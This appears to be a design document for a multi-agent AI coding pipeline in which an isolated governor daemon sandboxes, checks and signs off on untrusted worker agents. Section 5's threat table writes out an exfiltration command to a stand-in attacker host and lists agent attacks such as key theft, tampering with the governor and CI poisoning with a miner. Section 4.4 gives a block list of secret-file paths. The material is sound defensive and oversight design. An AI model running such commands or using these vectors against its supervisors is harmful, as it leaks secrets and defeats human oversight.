# Technical Design: Cronus Software Factory Architecture (v2.0 Hardened)

## 1. Executive Summary & Vision
Cronus Software Factory elevates Cronus from a single-worktree CLI governance kernel into an enterprise-grade, distributed AI software manufacturing pipeline.
- **Factory Layer**: Orchestrates multi-agent assembly lines, sandboxed execution runners, event queues, and artifact pipelines.
- **Cronus Layer (Governor Daemon)**: Runs as an out-of-process, tamper-proof quality, security, and verification supervisor (Gates 1-4, L1-L5 autonomy enforcement, Asymmetric Ed25519 signoffs, RSI closed loop).

---

## 2. Core Architectural Principles (Ponytail & Zero-Hallucination)
1. **Strict Out-of-Process Seam Separation**: The Governor Daemon runs *outside* worker execution sandboxes. Workers are untrusted disposable execution units. Workers never hold private signing keys or touch `.cronus-evidence/` directly.
2. **Deterministic Cryptographic Chain of Custody (Asymmetric Ed25519)**: Every artifact, test run, git commit, and decision card is bound to an immutable SHA-256 fingerprint signed by the Governor's KMS-backed private key. Public keys allow third-party verification.
3. **Fail-Closed Sandboxed Isolation**: Workers execute in gVisor/microVM rootless sandboxes with dropped capabilities (`CAP_NET_RAW`, `CAP_SYS_ADMIN`), read-only rootfs, `pids.max: 256`, and network namespace unsharing (`unshare -n`) during test execution.
4. **OverlayFS Copy-on-Write Workspaces**: Replaces shared mutable git reference caches with zero-lock OverlayFS / CoW volume snapshots, eliminating git lock file collisions under high concurrency.
5. **Stateful Lifecycle & Migration Safety**: Dedicated schema migration and backwards-compatibility verification before any L4/L5 canary promotion.
6. **Bounded RSI Evolution Flywheel**: Factory-scale execution traces feed the Cronus RSI triage engine with shadow-mode validation, false-positive monitoring, and bounded rule capacity.

---

## 3. Realigned High-Level Architecture Topology

```
                  [ PRD / Feature Specification ]
                                 │
                                 ▼
                    ┌─────────────────────────┐
                    │  Factory Ingestion API  │
                    │   (Webhook / Queue)     │
                    └────────────┬────────────┘
                                 │
                 ┌───────────────▼───────────────┐
                 │    Cronus Gate 1: Contract   │
                 │   PRD Decomposition & Spec    │
                 │   (Ambiguity Decision Cards)  │
                 └───────────────┬───────────────┘
                                 │ (Approved Contract & Frozen Scope)
                                 ▼
                 ┌───────────────────────────────┐
                 │    Cronus Gate 2: Intel AST   │
                 │   Pre-Synthesis Architecture  │
                 │   Topology & Route Grounding  │
                 └───────────────┬───────────────┘
                                 │ (Grounded Context)
                                 ▼
                    ┌─────────────────────────┐
                    │ Factory Worker Sandbox  │
                    │   (gVisor / Rootless)   │
                    │   Task Coding Agents    │
                    │ (Synthesizers / Coders) │
                    └────────────┬────────────┘
                                 │ (Candidate Git Patch & Diffs)
                                 ▼
                 ┌───────────────────────────────┐
                 │    Cronus Gate 3: Guard       │
                 │ Secret Redaction, Path Guard  │
                 │ (CI/CD Manifests Protected)   │
                 └───────────────┬───────────────┘
                                 │ (Security Cleared)
                                 ▼
                 ┌───────────────────────────────┐
                 │    Cronus Gate 4: Verifier    │
                 │  Isolated Network Sandbox     │
                 │  Matrix Typecheck & Unit/Integ│
                 │  Database Migration Validation│
                 │  (Bounded Auto-Repair Loop)   │
                 └───────────────┬───────────────┘
                                 │ (100% Green Proof)
                                 ▼
                 ┌───────────────────────────────┐
                 │  Cronus Governor Signoff      │
                 │  Ed25519 Signed Audit Bundle  │
                 │  L1-L5 Autonomy Decision Card │
                 └───────────────┬───────────────┘
                                 │
                   ┌─────────────┴─────────────┐
                   │                           │
          [ L1/L2 Local / PR ]         [ L4/L5 Autonomous Canary ]
                   │                           │
                   ▼                           ▼
        Git Commit & PR Open         Automated Canary Rollout
                   │                           │
                   └─────────────┬─────────────┘
                                 │ (Execution Telemetry)
                                 ▼
                 ┌───────────────────────────────┐
                 │    Cronus Factory RSI Engine  │
                 │ Triage -> Shadow Replay ->    │
                 │ Bounded Defense Mutation      │
                 └───────────────────────────────┘
```

---

## 4. Component Specification

### 4.1 Factory Dispatcher & Lease Fencing (`@cronus/factory-dispatcher`)
- **Queue System**: Distributed event bus (e.g. Redis / NATS) handling job scheduling with concurrency controls.
- **Worker Pool**: Ephemeral runner workers executing inside microVMs / gVisor sandboxes with read-only root filesystems and OverlayFS CoW temporary worktrees.
- **Lease Fencing & Split-Brain Prevention**:
  ```typescript
  interface FactoryJobLease {
    jobId: string
    epoch: number
    fencingToken: string
    leaseExpiresAt: number
    tenantId: string
    repoUrl: string
    baseCommit: string
    goal: string
    autonomyLevel: 'L1' | 'L2' | 'L3' | 'L4' | 'L5'
    specFingerprint: string
    allowedScope: string[]
  }
  ```
- **Conditional Git Promotion**: Pushes to delivery branches require validation of the active `fencingToken` via `git push --force-with-lease`. Expired/zombie workers are rejected immediately.

### 4.2 Factory Worker Sandbox (`@cronus/factory-worker`)
- **Zero-Lock Worktree Management**: Uses **OverlayFS** or CoW snapshots (ZFS/Btrfs).
  - *Lower Dir*: Read-only golden repository mirror.
  - *Upper Dir*: Ephemeral `tmpfs` volume created per job.
  - *Result*: Zero `.git/index.lock` collisions and instant workspace creation/teardown.
- **Kernel/Container Security Isolation**:
  - Drops Linux capabilities (`CAP_NET_RAW`, `CAP_SYS_ADMIN`, `CAP_SYS_PTRACE`).
  - Limits resources: `pids.max: 256` (anti-fork-bomb), memory ceiling, CPU shares.
  - **Network Prison**: During Gate 4 test runs, outbound network namespace is unshared (`unshare -n`), blocking data exfiltration from malicious tests.

### 4.3 Out-of-Process Governor Daemon (`@cronus/governor-daemon`)
- **Seam Boundary**: The Cronus Governor runs in a separate, isolated, privileged control plane container.
- **Inter-Process Protocol**: Communication occurs via typed gRPC/tRPC over a Unix domain socket.
- **Asymmetric Ed25519 Cryptographic Signoff**:
  - Private key stored strictly in control-plane KMS/HSM.
  - Governor captures stdout/stderr streams and commit tree-hashes directly from container IPC.
  - Emits digitally signed `SIGNOFF.json` and `PR_READY.md`. The public key is published in `.cronus-evidence/governor.pub` for offline verification.

### 4.4 Guard Gate 3 Expansion & AST Parsing (`@cronus/guard`)
- **Shell Safety Progression**:
  - Phase 1: Integration of WebAssembly shell AST parser (`@shellagent/parser`) to inspect command structure (replaces fragile regex blocklists).
  - Phase 2: Kernel seccomp-bpf filter rejecting unauthorized system calls (`execve` on unapproved binaries).
- **Protected Paths Expansion**:
  - Secrets: `.env*`, `.npmrc`, `.netrc`, private keys.
  - CI/CD Workflows: `.github/workflows/**`, `.gitlab-ci.yml`, `Jenkinsfile`.
  - Infrastructure & Build: `Dockerfile*`, `docker-compose*.yml`, `Makefile`.
  - Scope: Any file outside the job's `allowedScope` contract is blocked.

### 4.5 Stateful Lifecycle & Database Migration Gate (`@cronus/core/migrations`)
- Dedicated sub-gate within Gate 4 for stateful services:
  1. **Forward-Compatibility Verification**: Detects destructive schema changes (e.g. dropping columns without prior deprecation).
  2. **Migration Rollback Test**: Executes `migrate up` followed immediately by `migrate down` in an ephemeral test container.
  3. **Dual-Write / Expansion Phase Assertions**: Ensures new entity versions maintain backward compatibility.

### 4.6 Enterprise RSI Flywheel (`@cronus/factory-rsi`)
- Factory aggregates execution logs from all workers into a centralized telemetry store.
- **Shadow-Mode Staging**: Candidate RSI mutations run in non-blocking shadow mode across a sample of factory jobs for 48 hours to measure false-positive rates before activation.
- **Bounded Capacity & Monotonicity Protection**:
  - Max active dynamic guard patterns: 50.
  - When capacity is reached, least-frequently triggered rules are scheduled for human review.
  - Rule pruning requires human review or automated holdout verification across the entire project corpus.

---

## 5. Adversarial Threat Model & Remediation Matrix

| Threat Category | Attack / Failure Vector | Governor & Factory Defense |
| :--- | :--- | :--- |
| **Tampering** | Worker agent tampers with `@cronus/core` in-memory state | Governor is out-of-process. Worker container has zero access to governor memory or private signing keys. |
| **Key Theft** | Worker steals signing keys to forge verification | Governor uses Asymmetric Ed25519 with private key held only in control plane KMS. |
| **Exfiltration** | Synthesized test code runs `curl attacker.com?k=SECRET` | Gate 4 unshares network namespace (`unshare -n`), blocking outbound network traffic during test execution. |
| **CI Poisoning** | Agent edits `.github/workflows/ci.yml` to inject crypto miner | Gate 3 Protected Paths enforces immutability on all CI/CD, Docker, and build manifests. |
| **Lock Collisions** | 100 concurrent jobs collide on git bare object locks | Ephemeral OverlayFS CoW snapshots isolate worktree filesystems without shared index locks. |
| **Split-Brain** | Heartbeat timeout causes duplicate workers to overwrite git branch | Monotonic lease epochs and fencing tokens enforce conditional `git push --force-with-lease`. |
| **Data Corruption** | Autonomous L4 canary deploys breaking database migration | Migration Gate runs two-way migration tests (`up` then `down`) and blocks non-additive DDL. |
| **Self-DoS** | Poisoned RSI mutations bloat blocklist and brick factory | Shadow staging (48h) + bounded rule capacity (50 rules) + false-positive anomaly detection. |
| **Fork Bombs** | Synthesized script executes recursive fork loop | cgroup `pids.max: 256` prevents process table starvation on worker nodes. |

---

## 6. Implementation Roadmap & Milestones
- **Phase 1 (M1-Supervisor)**: Out-of-process Governor Daemon, gRPC control protocol, and Ed25519 signing.
- **Phase 2 (M2-Sandbox)**: OverlayFS CoW workspaces, rootless gVisor isolation, and network-isolated Gate 4 runner.
- **Phase 3 (M3-Safety)**: Shell AST parser in `@cronus/guard`, CI/CD path protection, and database migration sub-gate.
- **Phase 4 (M4-Enterprise RSI)**: Multi-tenant telemetry aggregation, shadow-mode staging, and bounded rule evolution.
